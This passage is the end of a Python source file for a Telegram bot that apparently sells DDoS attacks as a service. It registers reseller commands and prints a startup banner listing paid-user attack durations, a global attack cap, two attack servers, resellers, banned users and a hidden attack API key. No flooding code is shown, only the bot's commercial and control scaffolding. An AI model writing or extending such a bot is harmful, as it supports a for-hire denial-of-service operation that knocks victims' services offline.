    application.add_handler(CommandHandler("reselling", reselling_command))
    application.add_handler(CommandHandler("resellers", resellers_command))
    
    # Callback handlers
    application.add_handler(CallbackQueryHandler(check_join_callback, pattern="check_join"))
    application.add_handler(CallbackQueryHandler(copy_code_callback, pattern="copy_code_"))
    
    print("\n" + "="*60)
    print("💀 BOT STARTED SUCCESSFULLY 💀")
    print("="*60)
    print(f"👑 ADMIN ID: {ADMIN_USER_ID}")
    print(f"⚡ PAID USERS: {PAID_USER_MAX_DURATION}s MAX")
    print(f"👥 GROUP USERS: {GROUP_USER_MAX_DURATION}s MAX")
    print(f"🖥️ MAX GLOBAL ATTACKS: {MAX_GLOBAL_ATTACKS}")
    print(f"🖥️ SERVERS: 2 (Server 1, Server 2)")
    print(f"🚫 BLOCKED PORTS: {len(BLOCKED_PORTS)}")
    print(f"🚫 BLOCKED IPS: {len(BLOCKED_IPS)}")
    print(f"🔄 RESELLERS: {len(resellers)}")
    print(f"🚫 BANNED USERS: {len(banned_users)}")
    print(f"🔧 MAINTENANCE MODE: {maintenance_mode}")
    print(f"📢 REQUIRED CHANNELS: {len(REQUIRED_CHANNELS)} (can be added via /addchannel)")
    print("="*60)
    print("✅ API CALL - SINGLE ATTEMPT (NO RETRY)")
    print("✅ API URL AND KEY ARE HIDDEN FROM ALL USERS (INCLUDING ADMIN)")
    print("✅ BOT IS RUNNING - EACH ATTACK GETS SEPARATE SERVER!")
    print("="*60 + "\n")
    
    application.run_polling()

if __name__ == '__main__':
    main()